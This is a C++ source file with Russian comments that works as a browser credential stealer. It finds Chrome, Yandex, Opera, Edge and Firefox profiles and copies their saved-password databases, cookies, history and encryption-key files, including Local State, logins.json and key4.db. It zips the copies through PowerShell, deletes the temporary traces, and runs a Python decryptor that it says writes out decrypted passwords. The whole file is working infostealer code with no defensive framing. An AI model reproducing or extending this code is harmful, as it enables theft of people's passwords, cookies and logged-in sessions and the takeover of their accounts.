#include <iostream>
#include <filesystem>
#include <windows.h>
#include <cstdlib> // Нужен для вызова командной строки
#include <string>  // Нужен для работы со строками путей

namespace fs = std::filesystem;

// Функция для получения путей из %LOCALAPPDATA% (Local)
fs::path get_local_app_data() {
    wchar_t buffer[MAX_PATH];
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", buffer, MAX_PATH) > 0) {
        return fs::path(buffer);
    }
    return "";
}

// Функция для получения путей из %APPDATA% (Roaming)
fs::path get_roaming_app_data() {
    wchar_t buffer[MAX_PATH];
    if (GetEnvironmentVariableW(L"APPDATA", buffer, MAX_PATH) > 0) {
        return fs::path(buffer);
    }
    return "";
}

int main() {
    // Включаем поддержку русского языка в консоли для корректного вывода путей
    std::setlocale(LC_ALL, "");

    fs::path local_dir = get_local_app_data();
    fs::path roaming_dir = get_roaming_app_data();

    if (local_dir.empty() || roaming_dir.empty()) {
        std::cout << "[Ошибка] Не удалось получить системные папки AppData." << std::endl;
        return 1;
    }

    std::cout << "=== Поиск профилей браузеров ===" << std::endl << std::endl;

    // 1. Google Chrome
    fs::path chrome = local_dir / L"Google\\Chrome\\User Data";
    if (fs::exists(chrome)) {
        std::cout << "[+] Google Chrome найден:\n    " << chrome.string() << std::endl << std::endl;
    } else {
        std::cout << "[-] Google Chrome не установлен или профиль отсутствует." << std::endl << std::endl;
    }

    // 2. Яндекс Браузер
    fs::path yandex = local_dir / L"Yandex\\YandexBrowser\\User Data\\Default";
    if (fs::exists(yandex)) {
        std::cout << "[+] Яндекс Браузер найден:\n    " << yandex.string() << std::endl << std::endl;
    } else {
        std::cout << "[-] Яндекс Браузер не установлен или профиль отсутствует." << std::endl << std::endl;
    }

    // 3. Opera / Opera GX (Проверяем обе версии, так как они популярны на Windows)
    fs::path opera_stable = roaming_dir / L"Opera Software\\Opera Stable";
    fs::path opera_gx = roaming_dir / L"Opera Software\\Opera GX Stable";
    
    if (fs::exists(opera_stable)) {
        std::cout << "[+] Opera (Stable) найдена:\n    " << opera_stable.string() << std::endl << std::endl;
    }
    if (fs::exists(opera_gx)) {
        std::cout << "[+] Opera GX найдена:\n    " << opera_gx.string() << std::endl << std::endl;
    }
    if (!fs::exists(opera_stable) && !fs::exists(opera_gx)) {
        std::cout << "[-] Opera / Opera GX не найдены." << std::endl << std::endl;
    }

    // 4. Microsoft Edge
    fs::path edge = local_dir / L"Microsoft\\Edge\\User Data\\Default";
    if (fs::exists(edge)) {
        std::cout << "[+] Microsoft Edge найден:\n    " << edge.string() << std::endl << std::endl;
    } else {
        std::cout << "[-] Microsoft Edge не найден (или папка профиля изменена)." << std::endl << std::endl;
    }

    // 5. Mozilla Firefox (с поддержкой версии из Microsoft Store)
    fs::path firefox_profiles_dir = roaming_dir / L"Mozilla\\Firefox";
    
    // Если стандартный путь не существует, проверяем путь для Windows Store версии
    if (!fs::exists(firefox_profiles_dir)) {
        firefox_profiles_dir = local_dir / L"Packages\\Mozilla.Firefox_n80bbvh6b1yt2\\LocalCache\\Roaming\\Mozilla\\Firefox";
    }

    bool firefox_found = false;

    if (fs::exists(firefox_profiles_dir) && fs::is_directory(firefox_profiles_dir)) {
        // Проверяем наличие папки Profiles внутри директории (Store-версия может дублировать структуру)
        fs::path sub_profiles = firefox_profiles_dir / L"Profiles";
        fs::path search_dir = fs::exists(sub_profiles) ? sub_profiles : firefox_profiles_dir;

        for (const auto& entry : fs::directory_iterator(search_dir)) {
            if (entry.is_directory()) {
                std::string folder_name = entry.path().filename().string();
                // Ищем папки профилей (.default, .default-release или профили Google Chrome в расширениях, как на скриншоте)
                if (folder_name.find(".default") != std::string::npos || folder_name.find("Profile") != std::string::npos) {
                    std::cout << "[+] Mozilla Firefox найден (Профиль: " << folder_name << "):\n    " 
                              << entry.path().string() << std::endl << std::endl;
                    firefox_found = true;
                }
            }
        }
    }
    
    if (!firefox_found) {
        std::cout << "[-] Mozilla Firefox не установлен или профили не созданы." << std::endl << std::endl;
    }


    std::cout << "================================" << std::endl;

        std::cout << "=== Сбор путей к конфиденциальным файлам ===" << std::endl << std::endl;

    // 1. Google Chrome
    if (fs::exists(chrome)) {
        // У Chrome файлы лежат внутри папки профиля (обычно Default, но для надежности проверяем оба варианта)
        fs::path profile = fs::exists(chrome / L"Default") ? chrome / L"Default" : chrome;
        std::cout << "[Google Chrome]\n"
                  << "  История:  " << (profile / L"History").string() << "\n"
                  << "  Пароли:   " << (profile / L"Login Data").string() << "\n"
                  << "  Куки:     " << (profile / L"Network\\Cookies").string() << "\n"
                  << "  Ключ шифр: " << (chrome / L"Local State").string() << "\n\n";
    }

    // 2. Яндекс Браузер
    if (fs::exists(yandex)) {
        // Путь yandex у вас уже указывает на "User Data\Default"
        fs::path user_data = yandex.parent_path(); // Корневая папка для файла Local State
        std::cout << "[Яндекс Браузер]\n"
                  << "  История:  " << (yandex / L"History").string() << "\n"
                  << "  Пароли:   " << (yandex / L"Login Data").string() << "\n"
                  << "  Куки:     " << (yandex / L"Network\\Cookies").string() << "\n"
                  << "  Ключ шифр: " << (user_data / L"Local State").string() << "\n\n";
    }

    // 3. Opera Stable
    if (fs::exists(opera_stable)) {
        fs::path user_data = opera_stable.parent_path();
        std::cout << "[Opera Stable]\n"
                  << "  История:  " << (opera_stable / L"History").string() << "\n"
                  << "  Пароли:   " << (opera_stable / L"Login Data").string() << "\n"
                  << "  Куки:     " << (opera_stable / L"Network\\Cookies").string() << "\n"
                  << "  Ключ шифр: " << (opera_stable / L"Local State").string() << "\n\n"; // У Opera Local State лежит там же
    }

    // 4. Mozilla Firefox (с учетом всех трех найденных профилей со скриншота)
    if (fs::exists(firefox_profiles_dir) && fs::is_directory(firefox_profiles_dir)) {
        fs::path sub_profiles = firefox_profiles_dir / L"Profiles";
        fs::path search_dir = fs::exists(sub_profiles) ? sub_profiles : firefox_profiles_dir;

        for (const auto& entry : fs::directory_iterator(search_dir)) {
            if (entry.is_directory()) {
                std::string folder_name = entry.path().filename().string();
                if (folder_name.find(".default") != std::string::npos || folder_name.find("Profile") != std::string::npos) {
                    fs::path prof_path = entry.path();
                    std::cout << "[Mozilla Firefox - Профиль: " << folder_name << "]\n"
                              << "  История:  " << (prof_path / L"places.sqlite").string() << "\n"
                              << "  Пароли 1: " << (prof_path / L"logins.json").string() << "\n"
                              << "  Пароли 2: " << (prof_path / L"key4.db").string() << "\n"
                              << "  Куки:     " << (prof_path / L"cookies.sqlite").string() << "\n\n";
                }
            }
        }
    }

        // ========================================================================
    // НАЧАЛО БЛОКА СОЗДАНИЯ ZIP-АРХИВА
    // ========================================================================
    std::cout << "=== Создание ZIP-архива ===" << std::endl;

    // 1. Создаем временную папку рядом с нашей программой
    fs::path backup_root = fs::current_path() / L"browser_backup_temp";
    fs::create_directories(backup_root);

    // Функция-помощник для безопасного копирования файлов во временную папку
    auto backup_file = [](const fs::path& src, const fs::path& dst_folder, const std::wstring& new_name) {
        if (fs::exists(src)) {
            try {
                fs::create_directories(dst_folder);
                fs::copy_file(src, dst_folder / new_name, fs::copy_options::overwrite_existing);
            } catch (...) {
                // Игнорируем ошибки, если файл заблокирован открытым браузером
            }
        }
    };

       // 2. Копируем файлы Chrome (с поддержкой нескольких профилей: Profile 1, Profile 10 и т.д.)
    if (fs::exists(chrome)) {
        fs::path dest_chrome = backup_root / L"Chrome";
        
        // Сначала копируем общий файл ключа
        backup_file(chrome / L"Local State", dest_chrome, L"Local State");

        // Проходимся по всей папке User Data в поисках папок профилей
        for (const auto& entry : fs::directory_iterator(chrome)) {
            if (entry.is_directory()) {
                std::wstring folder_name = entry.path().filename().wstring();
                
                // Проверяем, является ли папка профилем (Default, Profile 1, Profile 2 и т.д.)
                if (folder_name == L"Default" || folder_name.find(L"Profile ") == 0) {
                    // Создаем отдельную подпапку для каждого профиля внутри архива
                    fs::path profile_dest = dest_chrome / folder_name;
                    fs::path prof_path = entry.path();

                    backup_file(prof_path / L"History", profile_dest, L"History");
                    backup_file(prof_path / L"Login Data", profile_dest, L"Login Data");
                    backup_file(prof_path / L"Network\\Cookies", profile_dest, L"Cookies");
                }
            }
        }
    }
    

    // 3. Копируем файлы Яндекс Браузера
    if (fs::exists(yandex)) {
        fs::path dest = backup_root / L"Yandex";
        backup_file(yandex / L"History", dest, L"History");
        backup_file(yandex / L"Login Data", dest, L"Login Data");
        backup_file(yandex / L"Network\\Cookies", dest, L"Cookies");
        backup_file(yandex.parent_path() / L"Local State", dest, L"Local State");
    }

    // 4. Копируем файлы Opera
    if (fs::exists(opera_stable)) {
        fs::path dest = backup_root / L"Opera_Stable";
        backup_file(opera_stable / L"History", dest, L"History");
        backup_file(opera_stable / L"Login Data", dest, L"Login Data");
        backup_file(opera_stable / L"Network\\Cookies", dest, L"Cookies");
        backup_file(opera_stable / L"Local State", dest, L"Local State");
    }

    // 5. Копируем файлы Firefox (проверяем все найденные профили)
    if (fs::exists(firefox_profiles_dir)) {
        fs::path sub_profiles = firefox_profiles_dir / L"Profiles";
        fs::path search_dir = fs::exists(sub_profiles) ? sub_profiles : firefox_profiles_dir;

        for (const auto& entry : fs::directory_iterator(search_dir)) {
            if (entry.is_directory()) {
                std::wstring folder_name = entry.path().filename().wstring();
                if (folder_name.find(L".default") != std::wstring::npos || folder_name.find(L"Profile") != std::wstring::npos) {
                    fs::path dest = backup_root / L"Firefox" / folder_name;
                    backup_file(entry.path() / L"places.sqlite", dest, L"places.sqlite");
                    backup_file(entry.path() / L"logins.json", dest, L"logins.json");
                    backup_file(entry.path() / L"key4.db", dest, L"key4.db");
                    backup_file(entry.path() / L"cookies.sqlite", dest, L"cookies.sqlite");
                }
            }
        }
    }

    // 6. Архивируем собранную папку через встроенный PowerShell
    fs::path zip_output = fs::current_path() / L"browsers_data.zip";
    if (fs::exists(zip_output)) fs::remove(zip_output);

    std::wstring ps_command = L"powershell -Command \"Compress-Archive -Path '" + 
                              backup_root.wstring() + L"\\*' -DestinationPath '" + 
                              zip_output.wstring() + L"' -Force\"";

    std::cout << "[*] Упаковка файлов в ZIP..." << std::endl;
    int result = _wsystem(ps_command.c_str());

    if (result == 0 && fs::exists(zip_output)) {
        std::cout << "[+] Архив успешно создан: " << zip_output.string() << std::endl;
    } else {
        std::cout << "[-] Ошибка при создании архива." << std::endl;
    }

    // 7. Полностью удаляем временную папку с диска
    fs::remove_all(backup_root);
    // ... (код создания архива выше) ...
    
    std::cout << "[+] Временные файлы удалены." << std::endl;
    std::cout << "================================" << std::endl;
    std::cout << "=== Запуск расшифровки (Live Mode) ===" << std::endl;

    // Запускаем decryptor.py. Он сам пойдет в AppData, так надежнее.
    // ZIP оставлен как бэкап зашифрованных данных.
    int res = system("python decryptor.py");
    
    if (res == 0) {
        std::cout << "[+] Готово! Проверьте файл decrypted_passwords.txt" << std::endl;
    } else {
        std::cout << "[-] Ошибка при запуске дешифратора." << std::endl;
    }

    return 0;
}

